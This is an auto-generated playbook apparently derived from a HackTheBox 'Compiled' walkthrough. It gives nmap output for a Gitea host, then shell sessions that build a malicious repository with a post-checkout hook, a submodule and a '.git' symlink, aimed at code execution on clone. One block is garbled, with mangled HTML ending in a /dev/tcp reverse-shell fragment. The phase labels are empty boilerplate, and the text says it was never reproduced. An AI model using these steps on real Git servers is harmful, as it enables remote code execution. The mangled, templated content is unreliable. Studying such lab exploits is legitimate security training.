# Git

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2ED5A0E4D8396193`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Compiled/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Compiled/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Git.

## Concept

Reproduce the documented solution for Git and recover the flag.

## Objective

Reproduce the documented solution for Git and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, netcat, python, strings, file, hashcat, john, git, impacket, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Sat Jul 26 14:54:50 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.39s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT STATE SERVICE VERSION
3000/tcp open http Golang net/http server
|_http-title: Git
| fingerprint-strings:
| GenericLines, Help, RTSPRequest:
| HTTP/1.1 400 Bad Request
| Content-Type: text/plain; charset=utf-8
| Connection: close
| Request
| GetRequest:
| HTTP/1.0 200 OK
| Cache-Control: max-age=0, private, must-revalidate, no-transform
| Content-Type: text/html; charset=utf-8
| Set-Cookie: i_like_gitea=cf4e58157228cad5; Path=/; HttpOnly; SameSite=Lax
| Set-Cookie: _csrf=S4beFhdekkSiiBs3ymKhrH4wcQM6MTc1MzUwNTc5MTI2NDY3NzUwMA; Path=/; Max-Age=86400; HttpOnly; SameSite=Lax
| X-Frame-Options: SAMEORIGIN
| Date: Sat, 26 Jul 2025 04:56:31 GMT
|

html

|

|

|

|

Git

|

\n

\n

\n\t

\n\t

Git

\n\t

& /dev/tcp/{target_ip}/443 0>&1
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/hook]
└─$ git add y/hooks/post-checkout
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/hook]
└─$ git commit -m "post-checkout"
[main (root-commit) 1bdd6c8] post-checkout
 1 file changed, 1 insertion(+)
 create mode 100755 y/hooks/post-checkout
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/hook]
└─$ git push 
Username for 'http://{target_ip}:3000': wither
Password for 'http://wither@{target_ip}:3000': 
Enumerating objects: 5, done.
Counting objects: 100% (5/5), done.
Writing objects: 100% (5/5), 331 bytes | 331.00 KiB/s, done.
Total 5 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
remote: . Processing 1 references
remote: Processed 1 references in total
To http://{target_ip}:3000/wither/hook.git
 * [new branch] main -> main

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled]
└─$ git clone http://{target_ip}:3000/wither/captain.git
Cloning into 'captain'...
warning: You appear to have cloned an empty repository.
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled]
└─$ cd captain

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ git submodule add --name x/y http://{target_ip}:3000/wither/hook.git A/modules/x
Cloning into '/home/wither/Templates/htb-labs/Compiled/captain/A/modules/x'...
remote: Enumerating objects: 5, done.
remote: Counting objects: 100% (5/5), done.
remote: Total 5 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (5/5), done.
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ git commit -m "add-submodule"
[main (root-commit) efe3354] add-submodule
 2 files changed, 4 insertions(+)
 create mode 100644 .gitmodules
 create mode 160000 A/modules/x

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ printf ".git" > dotgit.txt
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ git hash-object -w --stdin  dot-git.hash
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ printf "120000 %s 0\ta\n" "$(cat dot-git.hash)" > index.info
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ git update-index --index-info < index.info

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ git commit -m "add-symlink"
[main db7ed38] add-symlink
 1 file changed, 1 insertion(+)
 create mode 120000 a
 
┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain]
└─$ git push
Username for 'http://{target_ip}:3000': wither
Password for 'http://wither@{target_ip}:3000': 
Enumerating objects: 8, done.
Counting objects: 100% (8/8), done.
Delta compression using up to 2 threads
Compressing objects: 100% (5/5), done.
Writing objects: 100% (8/8), 602 bytes | 602.00 KiB/s, done.
Total 8 (delta 1), reused 0 (delta 0), pack-reused 0 (from 0)
remote: . Processing 1 references
remote: Processed 1 references in total
To http://{target_ip}:3000/wither/captain.git
 * [new branch] main -> main

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Compiled/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Compiled/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
